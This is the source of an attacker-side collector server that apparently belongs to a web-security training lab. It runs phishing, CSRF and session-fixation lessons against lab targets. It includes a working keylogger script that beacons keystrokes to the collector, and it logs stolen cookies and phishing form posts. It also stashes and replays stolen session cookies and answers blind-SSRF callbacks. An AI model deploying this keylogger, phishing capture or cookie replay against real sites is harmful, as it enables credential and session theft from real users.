"""The attacker's collector: where XSS payloads send what they steal.

Listens on COLLECTOR_BIND:8000 (the attacker's fixed address on `nordvik`, 10.68.0.20) and, when
set, on COLLECTOR_PUBLIC_BIND:8000 (its address on the stand-in internet, 198.51.100.20, where the
A10 fetch worker's out-of-band callbacks arrive): two listeners and one log, never a wildcard
address. The public listener answers /oob/ only (PublicHandler); every other path and method is a 404
there, so an SSRF through the worker can't read the loot or reach the lessons' pages. The gateway publishes the first on 127.0.0.1:8091 for payloads running in the
presenter's browser; the victim bot and the targets reach it directly on `nordvik`.

  GET /c, GET /k     log the request line (path and query), 204
  POST /c, POST /k   log the body as well (sendBeacon sends text/plain), 204
  GET /k.js          the keylogger, as text/javascript (logged too): it sends the keys typed on a lesson page
                     to /oob/<mode>/<keys> (Tab and Enter as "/", at most 120 characters), so they show on loot/oob
  GET|HEAD|POST /oob/<anything>   an out-of-band callback (blind SSRF): logs the method, path, source
                     address, User-Agent and Authorization (each capped at 200 characters), 200, no body
  GET /log.txt       the last 200 log lines, as text/plain
  GET /              "Loot": the last 30 lines, HTML-escaped, refreshed every 3 s, no scripts
  GET /loot/oob/<mode>   "Callbacks · <mode>" (D2): the last 20 /oob/<mode>/ lines of the log as a table,
                     newest first, HTML-escaped, refreshed every 3 s, no script but frame.js (the Victim pane's
                     address bar and the guided stage's stills); the gateway lets the presenter frame it. Not
                     logged. An /oob/ path is logged with its whitespace percent-encoded, so no path can write
                     a second ` from=… ua=[…] auth=[…]` into its line.
  GET /<kind>/<page>/<mode>   an attacker page from /opt/pages (PAGES), for one lesson mode (logged)
  GET /phish/portal-sid/<mode>, /phish/portal-sid-issued/<mode>, /phish/sso/<mode>,
      /phish/sso-issued/<mode>   the A07 session fixation links: log a session id, 303 to the target
  POST /phish/portal/<mode>   the phishing form: logs the body, 303 back to the real portal
  POST /use-cookie/<variant>/<mode>   the attacker's own shell stashes a cookie value (only from the
                     collector's own address, 403 from anywhere else); logs its name and length, never the
                     value; 204
  GET /phish/use-cookie-<variant>/<mode>   sets the cookie stashed for that variant and mode on the mode's
                     path, 303 to the target's page (404 with nothing stashed for that variant and mode)
  GET /pages/<file>  the attacker pages' scripts and stylesheet (STATIC)
  anything else      404

The attacker pages (the A01 CSRF decoys and the phishing look-alike, the LLM lab's look-alike refund page, the A05 prize game and refund check) are fixed files loaded once at
start; the A07 fixation pages are PAGES entries of kind "redirect", handled in code with no file. A
request picks one by an exact (kind, page) key and a mode from MODES, so no request path ever
reaches the file system. The one VIEW entry, loot/oob, is drawn from the log in code (oob_page). Their placeholders are replaced with constants: {{portal}} (the lesson
mode's portal base, as the browser reaches it), {{portal_origin}}, {{presenter}} and {{mode}}. The
gateway lets the presenter frame /csrf/ and /phish/ (they open in the Victim pane) and the three
/loot/oob/<mode> pages (D2); nothing else.

Everything logged is attacker-controlled, so it is treated as text: the path is percent-decoded
(a stolen cookie reads as it was sent), control characters become "·" (no forged log lines), the
body is capped, and the loot page escapes every value and forbids scripts with its CSP. The log
is /home/kali/collector.log (tmpfs), opened in append mode for each write so `: > ~/collector.log`
empties it; it is trimmed to its last lines when it passes MAX_LOG_BYTES, so memory stays bounded.
"""

import html
import http.client
import ipaddress
import os
import re
import sys
import threading
import time
from collections import deque
from datetime import datetime, timezone
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import parse_qs, quote, unquote, urlsplit

PORT = 8000
PAGES_DIR = "/opt/pages"
REDIRECT = "redirect"
# A page the collector draws from its log (no file, no lesson's variant): the out-of-band callbacks (D2).
VIEW = "view"
# (kind, page) -> (file in PAGES_DIR, or "redirect" for a page handled in code; the variant whose
# modes it attacks). The keys and PAGE_ROUTE match packages/trace/src/attacker-pages.ts
# (ATTACKER_PAGES, ATTACKER_PAGE), which the presenter and the victim bot check against;
# test/unit/attacker-pages.test.ts compares them.
PAGES = {
    ("csrf", "einvoice"): ("csrf-einvoice.html", "csrf-get"),
    ("csrf", "einvoice-quiet"): ("csrf-einvoice-quiet.html", "csrf-get"),
    ("csrf", "refund"): ("csrf-refund.html", "csrf-auto-post"),
    ("csrf", "refund-json"): ("csrf-refund-json.html", "csrf-auto-post"),
    ("csrf", "sharing"): ("csrf-sharing.html", "csrf-token-unchecked"),
    ("csrf", "sharing-notoken"): ("csrf-sharing-notoken.html", "csrf-token-unchecked"),
    ("csrf", "prize"): ("csrf-prize.html", "clickjacking"),
    ("csrf", "prize-reveal"): ("csrf-prize-reveal.html", "clickjacking"),
    ("csrf", "prize-overview"): ("csrf-prize-overview.html", "clickjacking"),
    ("csrf", "prize-overview-reveal"): ("csrf-prize-overview-reveal.html", "clickjacking"),
    ("csrf", "cors-account"): ("csrf-cors-account.html", "cors-reflect-origin"),
    ("csrf", "cors-account-simple"): ("csrf-cors-account-simple.html", "cors-reflect-origin"),
    ("phish", "portal"): ("phish-portal.html", "open-redirect"),
    ("phish", "refund"): ("phish-refund.html", "review-summary-injection"),
    ("phish", "portal-sid"): ("redirect", "session-id-in-url"),
    ("phish", "portal-sid-issued"): ("redirect", "session-id-in-url"),
    ("phish", "sso"): ("redirect", "session-fixation"),
    ("phish", "sso-issued"): ("redirect", "session-fixation"),
    ("phish", "use-cookie-cleartext-login"): (REDIRECT, "cleartext-login"),
    ("phish", "use-cookie-ecb-prefs-cookie"): (REDIRECT, "ecb-prefs-cookie"),
    ("phish", "use-cookie-jwt-alg-none"): (REDIRECT, "jwt-alg-none"),
    ("phish", "use-cookie-jwt-weak-secret"): (REDIRECT, "jwt-weak-secret"),
    ("phish", "use-cookie-random-share-link"): (REDIRECT, "random-share-link"),
    ("phish", "use-cookie-token-in-localstorage"): (REDIRECT, "token-in-localstorage"),
    ("phish", "use-cookie-nosqli-login-bypass"): (REDIRECT, "nosqli-login-bypass"),
    ("phish", "use-cookie-xss-cookie-theft"): (REDIRECT, "xss-cookie-theft"),
    ("phish", "use-cookie-session-logout"): (REDIRECT, "session-logout"),
    ("phish", "use-cookie-mfa-code-brute-force"): (REDIRECT, "mfa-code-brute-force"),
    ("phish", "use-cookie-unsigned-cookie"): (REDIRECT, "unsigned-cookie"),
    ("loot", "oob"): (VIEW, None),
}
MODES = ("vulnerable", "naive", "fixed")
# /pages/<file> -> its content type.
STATIC = {
    "autosubmit.js": "text/javascript; charset=utf-8",
    "frame.js": "text/javascript; charset=utf-8",
    "outlet.css": "text/css; charset=utf-8",
    "masked.css": "text/css; charset=utf-8",
    "clickjack.css": "text/css; charset=utf-8",
    "cors.js": "text/javascript; charset=utf-8",
}
# The use-cookie stash (A02's R15, extended by the A03 and A07 lessons that replay a stolen session): the variants
# whose stolen or forged value lands in the Victim pane as a cookie: variant -> (the cookie names it sets, the
# target's page under /v/<variant>/<mode>/ it lands on). A lesson with two names (session-logout: the session, then the
# remember-me token) needs the stash's `<name>=` prefix, which picks the name. The helper
# attacker/tools/use-cookie.py holds the same names (test/unit/attacker-tools.test.ts compares them).
USE_COOKIE = {
    "cleartext-login": (("nordvik_portal_session",), "overview"),
    "ecb-prefs-cookie": (("nordvik_prefs",), "backoffice"),
    "jwt-alg-none": (("nordvik_try_token",), "api"),
    "jwt-weak-secret": (("nordvik_try_token",), "api"),
    "token-in-localstorage": (("nordvik_try_token",), "api"),
    # A share token, not a cookie: the page sets nothing and lands on the share link (landing + token).
    "random-share-link": ((), "share/"),
    "nosqli-login-bypass": (("nordvik_club",), "club"),
    "xss-cookie-theft": (("nordvik_session",), "admin"),
    "session-logout": (("nordvik_portal_session", "nordvik_portal_remember"), "invoices"),
    "mfa-code-brute-force": (("nordvik_portal_session",), "invoices"),
    # A08: the shop's role cookie, forged with cookie-json.py; it lands on the back office.
    "unsigned-cookie": (("nordvik_profile",), "admin"),
}
# The lessons on the shop (the others are on the portal), and a cookie that sits below the mode's path: the Club
# sets its cookie on `<mode>/club`, so a cookie on `<mode>/` would sit beside it instead of replacing it.
USE_COOKIE_SHOP = ("nosqli-login-bypass", "xss-cookie-theft", "unsigned-cookie")
USE_COOKIE_SUBPATH = {"nosqli-login-bypass": "club"}
# A share token as the portal checks it: nothing that could step out of share/ (no "/", ".", "%").
SHARE_TOKEN = re.compile(r"[A-Za-z0-9_-]{1,128}")
STASH_ROUTE = re.compile(r"^/use-cookie/([a-z0-9-]{1,40})/([a-z]+)$")
STASH_VALUE = re.compile(r"[A-Za-z0-9._~+/=%-]{1,1024}")
STASH_SECONDS = 600
PAGE_ROUTE = re.compile(r"^/(csrf|phish|loot)/([a-z0-9-]{1,40})/([a-z]+)$")
LOG = "/home/kali/collector.log"
MAX_BODY = 16 * 1024
MAX_VALUE = 2000
MAX_OOB_VALUE = 200
MAX_LOG_BYTES = 1024 * 1024
LOG_LINES = 200
LOOT_LINES = 30
OOB_ROWS = 20
# One /oob/ line as oob() writes it, anchored at both ends: time, method, path, the caller's address, its
# User-Agent and Authorization. A line that does not parse (a payload hit, a note, a cut line) is not a callback.
OOB_LINE = re.compile(
    r"^(\d{4}-\d\d-\d\dT(\d\d:\d\d:\d\d)Z) (GET|HEAD|POST) (/oob/\S*) from=(\d{1,3}(?:\.\d{1,3}){3}) ua=\[(.*)\] auth=\[(.*)\]$"
)
# The A07 session fixation ids: the attacker's own picks (portal sid, intranet PHP session id),
# and the shapes an id the target issued must have before the collector passes it on.
PORTAL_SID = "a7" * 32
SSO_SID = "fixatedbyattacker7a7a7a7a7a7a7a7"
SSO_COOKIE = "NORDVIK_SSO"
ISSUED_SID = re.compile(r"[0-9a-f]{64}")
ISSUED_SSO = re.compile(r"[A-Za-z0-9,-]{22,128}")
UPSTREAM_TIMEOUT = 3
# C0 controls (tab and newlines included), DEL and C1 controls, plus the Unicode line separators.
# Control characters, C1 controls, the line and paragraph separators and the bidirectional overrides and
# isolates (U+202A-U+202E, U+2066-U+2069): none reaches the log or the loot page as itself.
CONTROL = re.compile(r"[\x00-\x1f\x7f-\x9f\u2028\u2029\u202a-\u202e\u2066-\u2069]")

KEYLOGGER = """(() => {
  const origin = new URL(document.currentScript.src).origin;
  // The lesson mode from the page's own path (/v/<variant>/<mode>/...): the keys land on that mode's
  // loot/oob page. Any other page sends nothing.
  const mode = location.pathname.split("/")[3];
  if (!["vulnerable", "naive", "fixed"].includes(mode)) return;
  let b = "", sent = "";
  addEventListener("keydown", (e) => {
    if ([...e.key].length === 1 && !e.ctrlKey && !e.metaKey) b += e.key;
    else if (e.key === "Tab" || e.key === "Enter") b += "/";
    else if (e.key === "Backspace") b = b.slice(0, -1);
  }, true);
  const send = () => {
    const keys = b.replace(/[/]+$/, "").slice(0, 120);
    if (!keys || keys === sent) return;
    sent = keys;
    navigator.sendBeacon(origin + "/oob/" + mode + "/" + encodeURIComponent(keys).replace(/%2F/g, "/"));
  };
  addEventListener("submit", send, true);
  setInterval(send, 2000);
})();
""".encode()

LOOT = """<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta http-equiv="refresh" content="3">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Loot</title>
<style>
body {{ margin: 0; padding: 16px; background: #1c1b19; color: #e9e4d8; font: 14px/1.5 ui-monospace, Menlo, Consolas, monospace; }}
h1 {{ margin: 0 0 8px; font-size: 16px; }}
pre {{ margin: 0; white-space: pre-wrap; overflow-wrap: anywhere; }}
p {{ color: #b0a993; }}
</style>
</head>
<body>
<h1>Loot</h1>
{body}
</body>
</html>
"""


# The out-of-band callbacks of one mode, as the Victim pane shows them: light, like the targets, and small
# enough that 20 rows fit the pane (the font follows the frame's size; long values wrap, never scroll sideways).
OOB_PAGE = """<!doctype html>
<html lang="en" data-presenter-origin="{presenter}">
<head>
<meta charset="utf-8">
<meta http-equiv="refresh" content="3">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Callbacks · {mode}</title>
<style>
/* Readable in the split Victim pane: at least 12 px. The page scrolls down (the head row stays), never sideways. */
html {{ color-scheme: light; font-size: clamp(12px, 1.35vw, 14px); }}
body {{ margin: 0; padding: .4rem .7rem; background: #ffffff; color: #1f2328; font: 1rem/1.3 ui-monospace, Menlo, Consolas, monospace; }}
header {{ display: flex; flex-wrap: wrap; align-items: baseline; gap: 0 .8rem; margin: 0 0 .3rem; font-family: system-ui, -apple-system, "Segoe UI", sans-serif; }}
h1 {{ margin: 0; font-size: 1.15rem; line-height: 1.3; font-weight: 700; }}
p {{ margin: 0; color: #59636e; font-family: system-ui, -apple-system, "Segoe UI", sans-serif; }}
table {{ width: 100%; border-collapse: collapse; }}
th, td {{ padding: .1rem .5rem .1rem 0; border-bottom: 1px solid #eaeef2; text-align: left; vertical-align: top; overflow-wrap: anywhere; }}
th {{ position: sticky; top: 0; background: #ffffff; font-family: system-ui, -apple-system, "Segoe UI", sans-serif; font-weight: 600; color: #59636e; }}
/* Time, Method and From never break; Path and Authorization wrap where they must. */
th, td:nth-child(1), td:nth-child(2), td:nth-child(4) {{ white-space: nowrap; }}
td.ua {{ max-width: 12ch; white-space: nowrap; overflow: hidden; text-overflow: ellipsis; }}
mark {{ background: #fff1a8; color: #1f2328; }}
</style>
<script src="/pages/frame.js" defer></script>
</head>
<body>
{body}
</body>
</html>
"""
OOB_CSP = "default-src 'none'; script-src 'self'; style-src 'unsafe-inline'"


def oob_rows(mode):
    """The last OOB_ROWS callbacks whose path starts with /oob/<mode>/, newest first, as parsed tuples."""
    prefix = "/oob/%s/" % mode
    found = []
    for line in reversed(tail(None)):
        m = OOB_LINE.fullmatch(line)
        if m and m.group(4).startswith(prefix):
            found.append(m.groups()[1:])
            if len(found) == OOB_ROWS:
                break
    return found


def oob_page(mode):
    """The callbacks page for `mode` (from MODES): every value from the log is HTML-escaped."""
    rows = oob_rows(mode)
    if rows:
        cells = "".join(
            "<tr><td>%s</td><td>%s</td><td>%s</td><td>%s</td><td><mark>%s</mark></td><td class=\"ua\" title=\"%s\">%s</td></tr>\n"
            % tuple(html.escape(v) for v in (time_, method, path, source, auth, ua, ua))
            for time_, method, path, source, ua, auth in rows
        )
        body = (
            "<header><h1>Callbacks · %s</h1><p>%d callback%s to /oob/%s/ · newest first</p></header>\n"
            "<table>\n<thead><tr><th title=\"UTC\">Time</th><th>Method</th><th>Path</th>"
            "<th>From</th><th>Authorization</th><th>User-Agent</th></tr></thead>\n"
            "<tbody>\n%s</tbody>\n</table>"
        ) % (mode, len(rows), "" if len(rows) == 1 else "s", mode, cells)
    else:
        body = "<header><h1>Callbacks · %s</h1></header>\n<p>No callbacks for %s yet.</p>" % (mode, mode)
    return OOB_PAGE.format(presenter=PRESENTER_ORIGIN, mode=mode, body=body).encode()


def port_env(name, default):
    value = os.environ.get(name, default)
    if not re.fullmatch(r"[1-9][0-9]{0,4}", value) or int(value) > 65535:
        sys.exit("collector: %s must be a port number (got '%s')" % (name, value))
    return value


PORTAL_ORIGIN = "http://127.0.0.1:%s" % port_env("PORTAL_PORT", "8082")
SHOP_ORIGIN = "http://127.0.0.1:%s" % port_env("SHOP_PORT", "8081")
INTRANET_ORIGIN = "http://127.0.0.1:%s" % port_env("INTRANET_PORT", "8083")
PRESENTER_ORIGIN = "http://127.0.0.1:%s" % port_env("PRESENTER_PORT", "8080")
PAGE_CSP = (
    "default-src 'none'; script-src 'self'; style-src 'self' {p}; font-src data:; img-src 'self' {p}; "
    "form-action 'self' {p}; frame-src 'self' {p}; base-uri 'none'"
).format(p=PORTAL_ORIGIN)
# The A05 CORS pages (R13): their script reads the portal's account API and beacons to the collector's own /oob/,
# so they, and only they, may connect: to themselves and to the portal. The presenter's CSP and the gateway are
# unchanged; this is the attacker page's own policy.
CORS_PAGES = (("csrf", "cors-account"), ("csrf", "cors-account-simple"))
CORS_PAGE_CSP = PAGE_CSP + "; connect-src 'self' " + PORTAL_ORIGIN


def page_csp(key):
    """The CSP of the attacker page (kind, page): CORS_PAGE_CSP for the CORS pages, PAGE_CSP for every other."""
    return CORS_PAGE_CSP if key in CORS_PAGES else PAGE_CSP


def load(name):
    with open(os.path.join(PAGES_DIR, name), encoding="utf-8") as f:
        return f.read()


# Read once at start: a missing file stops the collector instead of failing a lesson later.
TEMPLATES = {key: load(name) for key, (name, _) in PAGES.items() if name not in (REDIRECT, VIEW)}
STATIC_FILES = {name: load(name).encode() for name in STATIC}


def render(key, mode):
    """The page for (kind, page) in `mode`; every value substituted is a constant or from MODES."""
    values = {
        "{{portal}}": "%s/v/%s/%s" % (PORTAL_ORIGIN, PAGES[key][1], mode),
        "{{portal_origin}}": PORTAL_ORIGIN,
        "{{presenter}}": PRESENTER_ORIGIN,
        "{{mode}}": mode,
    }
    page = re.sub(r"\{\{\w+\}\}", lambda m: values[m.group(0)], TEMPLATES[key])
    # The secret scanner's allow markers are for the repo, not for the page a victim or a demo audience sees.
    return re.sub(r"[ \t]*<!--\s*secret-scan:allow\s*-->", "", page).encode()


# Every page in every mode, rendered once at start: an unknown placeholder (a KeyError) stops the
# collector here instead of failing one lesson's page later.
RENDERED = {(key, mode): render(key, mode) for key in TEMPLATES for mode in MODES}


def upstream(host, port, path):
    """GET http://<host>:<port><path> without following redirects: (status, Location, [Set-Cookie]),
    the body unread, or None.

    `path` is built from constants and a mode from MODES only. Any failure (refused, timed out, not
    HTTP) is None."""
    conn = http.client.HTTPConnection(host, port, timeout=UPSTREAM_TIMEOUT)
    try:
        conn.request("GET", path)
        res = conn.getresponse()
        return res.status, res.getheader("Location") or "", res.msg.get_all("Set-Cookie") or []
    except (OSError, http.client.HTTPException):
        return None
    finally:
        conn.close()


def issued_sid(mode):
    """The sid the portal's session-id-in-url login issues for `mode` (from its Location), or None."""
    res = upstream("portal", 3000, "/v/session-id-in-url/%s/login" % mode)
    if not res:
        return None
    sid = parse_qs(urlsplit(res[1]).query).get("sid", [""])[0]
    return sid if ISSUED_SID.fullmatch(sid) else None


def issued_sso(mode):
    """The NORDVIK_SSO id the intranet's session-fixation sign-in issues for `mode`, or None."""
    res = upstream("intranet", 8080, "/v/session-fixation/%s/sso/login" % mode)
    if not res:
        return None
    for header in res[2]:
        name, _, rest = header.partition("=")
        value = rest.split(";", 1)[0]
        if name.strip() == SSO_COOKIE and ISSUED_SSO.fullmatch(value):
            return value
    return None


def page_key(route):
    """((kind, page), mode) for an attacker page route, or None."""
    m = PAGE_ROUTE.match(route)
    if not m or (m.group(1), m.group(2)) not in PAGES or m.group(3) not in MODES:
        return None
    return (m.group(1), m.group(2)), m.group(3)


# The stash: one (value, stored at) per (variant, mode, name), in memory, the last write wins (a lesson's first name clears its others). `time.monotonic`
# so a clock change cannot keep a value alive.
STASH = {}
stash_lock = threading.Lock()


def stashed(variant, mode):
    """The (cookie name, value) pairs stashed for `variant` in `mode` in the last STASH_SECONDS, in the lesson's order
    (an old entry is dropped); [] when there are none. A share-link lesson's one pair has the name None."""
    found = []
    with stash_lock:
        for name in USE_COOKIE[variant][0] or (None,):
            entry = STASH.get((variant, mode, name))
            if entry and time.monotonic() - entry[1] > STASH_SECONDS:
                del STASH[(variant, mode, name)]
                entry = None
            if entry:
                found.append((name, entry[0]))
    return found


# Reentrant: append() holds it while trim calls tail(). Readers take it too, so a request never reads
# the log while a trim has truncated it and not yet rewritten it.
lock = threading.RLock()


def clean(value):
    """One line of text: control characters become "·", capped at MAX_VALUE characters."""
    return CONTROL.sub("·", value)[:MAX_VALUE]


def clean_oob(value):
    """One /oob/ field: like clean(), capped at MAX_OOB_VALUE characters."""
    return CONTROL.sub("·", value)[:MAX_OOB_VALUE]


def oob_path(path):
    """An /oob/ path for its log line: decoded, but any whitespace percent-encoded again (a path is one word, so it
    can't write a second ` from=… ua=[…] auth=[…]` into the line); control characters become "·" first, then the cap."""
    text = CONTROL.sub("·", unquote(path, errors="replace"))
    return re.sub(r"\s", lambda m: quote(m.group(0)), text)[:MAX_OOB_VALUE]


def tail(count):
    """The last `count` lines of the log, or all of them for None (the file is capped, so this reads at most
    MAX_LOG_BYTES)."""
    with lock:
        try:
            with open(LOG, encoding="utf-8", errors="replace") as f:
                return [line.rstrip("\n") for line in deque(f, maxlen=count)]
        except FileNotFoundError:
            return []


def append(line):
    with lock:
        with open(LOG, "a", encoding="utf-8") as f:
            f.write(line + "\n")
            size = f.tell()
        if size > MAX_LOG_BYTES:
            keep = tail(LOG_LINES)
            with open(LOG, "w", encoding="utf-8") as f:
                f.write("".join(line + "\n" for line in keep))


class Handler(BaseHTTPRequestHandler):
    server_version = "collector"
    sys_version = ""
    # A stalled client can't hold a thread for long.
    timeout = 10

    def reply(self, status, body=b"", content_type=None, csp=None):
        self.send_response(status)
        if content_type:
            self.send_header("Content-Type", content_type)
        if csp:
            self.send_header("Content-Security-Policy", csp)
        self.send_header("X-Content-Type-Options", "nosniff")
        self.send_header("Cache-Control", "no-store")
        if status != 204:  # a 204 carries no Content-Length
            self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        if self.command != "HEAD":
            self.wfile.write(body)

    def route(self):
        return self.path.split("?", 1)[0]

    def record(self, body=""):
        stamp = datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")
        line = "%s %s %s" % (stamp, self.command, clean(unquote(self.path, errors="replace")))
        body = clean(body.strip())
        append(line + (" " + body if body else ""))

    def oob(self):
        """An out-of-band callback: log who called and what they carried, answer an empty 200."""
        stamp = datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")
        append("%s %s %s from=%s ua=[%s] auth=[%s]" % (
            stamp,
            self.command,
            oob_path(self.path),
            clean_oob(self.client_address[0]),
            clean_oob(self.headers.get("User-Agent") or ""),
            clean_oob(self.headers.get("Authorization") or ""),
        ))
        try:
            length = int(self.headers.get("Content-Length") or 0)
        except ValueError:
            length = 0
        if 0 < length <= MAX_BODY:
            self.rfile.read(length)  # the body is not logged; read it so the connection stays clean
        elif length != 0:
            self.close_connection = True
        self.reply(200)

    def do_GET(self):
        route = self.route()
        if route.startswith("/oob/"):
            return self.oob()
        if route in ("/c", "/k"):
            self.record()
            return self.reply(204)
        if route == "/k.js":
            self.record()
            return self.reply(200, KEYLOGGER, "text/javascript; charset=utf-8")
        if route == "/log.txt":
            text = "".join(line + "\n" for line in tail(LOG_LINES))
            return self.reply(200, text.encode(), "text/plain; charset=utf-8")
        if route == "/":
            lines = tail(LOOT_LINES)
            if lines:
                body = "<pre>%s</pre>" % html.escape("\n".join(lines))
            else:
                body = "<p>Nothing collected yet. Requests to /c and /k show up here.</p>"
            page = LOOT.format(body=body).encode()
            return self.reply(200, page, "text/html; charset=utf-8", "default-src 'none'; style-src 'unsafe-inline'")
        name = route[len("/pages/"):] if route.startswith("/pages/") else ""
        if name in STATIC:
            return self.reply(200, STATIC_FILES[name], STATIC[name])
        found = page_key(route)
        if found and PAGES[found[0]][0] == VIEW:
            # The attacker reading its own callbacks: not a visit, not logged.
            return self.reply(200, oob_page(found[1]), "text/html; charset=utf-8", OOB_CSP)
        if found and found[0][1].startswith("use-cookie-"):
            self.record()
            return self.use_cookie(PAGES[found[0]][1], found[1])
        if found and PAGES[found[0]][0] == REDIRECT:
            self.record()
            return self.fixation(found[0][1], found[1])
        if found:
            # The attacker reading its own decoy (a lesson's curl) is not a visit: no loot line.
            if self.client_address[0] != self.server.server_address[0]:
                self.record()
            return self.reply(200, RENDERED[found], "text/html; charset=utf-8", page_csp(found[0]))
        self.reply(404)

    def fixation(self, page, mode):
        """An A07 fixation link: log the session id, then 303 to the target's sign-in for `mode`."""
        cookie = None
        if page in ("portal-sid", "portal-sid-issued"):
            sid = PORTAL_SID if page == "portal-sid" else issued_sid(mode)
            value = "sid=%s" % sid
            location = "%s/v/session-id-in-url/%s/login?sid=%s" % (PORTAL_ORIGIN, mode, sid)
        else:
            sid = SSO_SID if page == "sso" else issued_sso(mode)
            value = "%s=%s" % (SSO_COOKIE, sid)
            # Cookie tossing: every 127.0.0.1 port is the same cookie host, so the intranet gets it.
            cookie = "%s; Path=/v/session-fixation/%s/; SameSite=Lax" % (value, mode)
            location = "%s/v/session-fixation/%s/sso/login" % (INTRANET_ORIGIN, mode)
        if sid is None:
            return self.reply(502, b"The page could not be loaded.", "text/plain; charset=utf-8")
        stamp = datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")
        append("%s fixation: %s" % (stamp, value))
        self.send_response(303)
        if cookie:
            self.send_header("Set-Cookie", cookie)
        self.send_header("Location", location)
        self.send_header("X-Content-Type-Options", "nosniff")
        self.send_header("Cache-Control", "no-store")
        self.send_header("Content-Length", "0")
        self.end_headers()

    def use_cookie(self, variant, mode):
        """phish/use-cookie-<variant>/<mode>: set that lesson's stashed cookies on the mode's path and 303 to the target's page."""
        pairs = stashed(variant, mode)
        if not pairs:
            return self.reply(404, b"Nothing stashed for this lesson and mode yet.", "text/plain; charset=utf-8")
        landing = USE_COOKIE[variant][1]
        path = "/v/%s/%s/" % (variant, mode)
        self.send_response(303)
        for name, value in pairs:
            if name is None:
                # random-share-link: the value is the share token (checked at the stash), and the link is the key.
                landing += value
            else:
                # Every 127.0.0.1 port is the same cookie host, so the portal and the shop get it (as the A07 fixation pages do).
                self.send_header("Set-Cookie", "%s=%s; Path=%s%s; HttpOnly; SameSite=Lax" % (name, value, path, USE_COOKIE_SUBPATH.get(variant, "")))
        names = USE_COOKIE[variant][0]
        if len(names) > 1:
            # A lesson with several cookies: expire each one this replay does not set, so a cookie the browser kept from
            # an earlier replay (session-logout's remember-me token) never gives a session-only replay a result of its own.
            sent = {name for name, _ in pairs}
            for name in names:
                if name not in sent:
                    self.send_header("Set-Cookie", "%s=; Path=%s%s; Max-Age=0; HttpOnly; SameSite=Lax" % (name, path, USE_COOKIE_SUBPATH.get(variant, "")))
        origin = SHOP_ORIGIN if variant in USE_COOKIE_SHOP else PORTAL_ORIGIN
        self.send_header("Location", "%s%s%s" % (origin, path, landing))
        self.send_header("X-Content-Type-Options", "nosniff")
        self.send_header("Cache-Control", "no-store")
        self.send_header("Content-Length", "0")
        self.end_headers()

    def stash(self, variant, mode):
        """POST /use-cookie/<variant>/<mode>: the attacker's own shell hands over a cookie value (204)."""
        # Only the collector's own address: the attacker box's shell, never the gateway, a target or the victim.
        if self.client_address[0] != self.server.server_address[0]:
            self.close_connection = True
            return self.reply(403)
        try:
            length = int(self.headers.get("Content-Length") or 0)
        except ValueError:
            return self.reply(400)
        if length < 0:
            return self.reply(400)
        if length > MAX_BODY:
            self.close_connection = True
            return self.reply(413)
        body = self.rfile.read(length).decode("utf-8", errors="replace")
        if variant not in USE_COOKIE or mode not in MODES:
            return self.reply(400)
        names = USE_COOKIE[variant][0]
        value = body[:-2] if body.endswith("\r\n") else body[:-1] if body.endswith("\n") else body
        if len(names) > 1:
            # Two cookies: the prefix says which one this value is (a name the lesson does not set is refused).
            name = next((n for n in names if value.startswith(n + "=")), None)
            if name is None:
                return self.reply(400)
        else:
            name = names[0] if names else None
        if name is not None and value.startswith(name + "="):
            value = value[len(name) + 1:]
        if not (SHARE_TOKEN if name is None else STASH_VALUE).fullmatch(value):
            return self.reply(400)
        with stash_lock:
            if len(names) > 1 and name == names[0]:
                # The first name (session-logout's session) starts a new jar: an earlier replay's later cookies go, so a
                # "session only" replay never carries a remember-me token left from a run minutes ago.
                for later in names[1:]:
                    STASH.pop((variant, mode, later), None)
            STASH[(variant, mode, name)] = (value, time.monotonic())
        stamp = datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")
        append("%s use-cookie: %s/%s %s (%d chars)" % (stamp, variant, mode, name or "share link", len(value)))
        self.reply(204)

    def do_POST(self):
        route = self.route()
        if route.startswith("/oob/"):
            return self.oob()
        stash = STASH_ROUTE.match(route)
        if stash:
            return self.stash(stash.group(1), stash.group(2))
        found = page_key(route)
        phish = found is not None and found[0] == ("phish", "portal")
        if route not in ("/c", "/k") and not phish:
            return self.reply(404)
        try:
            length = int(self.headers.get("Content-Length") or 0)
        except ValueError:
            return self.reply(400)
        if length < 0:
            return self.reply(400)
        if length > MAX_BODY:
            self.close_connection = True
            return self.reply(413)
        body = self.rfile.read(length).decode("utf-8", errors="replace")
        self.record(body)
        if phish:
            # Back to the real portal's invoices: the victim is signed in there and suspects nothing.
            self.send_response(303)
            self.send_header("Location", "%s/v/open-redirect/%s/invoices" % (PORTAL_ORIGIN, found[1]))
            self.send_header("X-Content-Type-Options", "nosniff")
            self.send_header("Cache-Control", "no-store")
            self.send_header("Content-Length", "0")
            self.end_headers()
            return
        self.reply(204)

    def do_HEAD(self):
        if self.route().startswith("/oob/"):
            return self.oob()
        self.reply(404)

    def do_other(self):
        self.reply(404)

    do_PUT = do_DELETE = do_PATCH = do_OPTIONS = do_other

    def log_message(self, fmt, *args):
        # The access log stays off: what was collected is in the collector's own log.
        pass

    def log_error(self, fmt, *args):
        sys.stderr.write("collector: %s\n" % (fmt % args))


class PublicHandler(Handler):
    """The listener on the stand-in internet: /oob/ and nothing else (no loot, no log, no pages, no POSTs)."""

    def do_GET(self):
        self.oob() if self.route().startswith("/oob/") else self.reply(404)

    do_POST = do_HEAD = do_GET

    def do_other(self):
        self.reply(404)

    do_PUT = do_DELETE = do_PATCH = do_OPTIONS = do_other


def specific_address(name, required):
    """The IPv4 address in the environment variable `name`, never a wildcard; None when optional and unset."""
    value = os.environ.get(name, "")
    if not required and not value:
        return None
    try:
        address = ipaddress.IPv4Address(value)
    except ValueError:
        sys.exit("collector: %s must be a specific IPv4 address" % name)
    if address.is_unspecified:
        sys.exit("collector: %s must be a specific IPv4 address" % name)
    return str(address)


def main():
    bind = specific_address("COLLECTOR_BIND", True)
    public = specific_address("COLLECTOR_PUBLIC_BIND", False)
    servers = [ThreadingHTTPServer((bind, PORT), Handler)]
    if public and public != bind:
        servers.append(ThreadingHTTPServer((public, PORT), PublicHandler))
    for extra in servers[1:]:
        threading.Thread(target=extra.serve_forever, daemon=True).start()
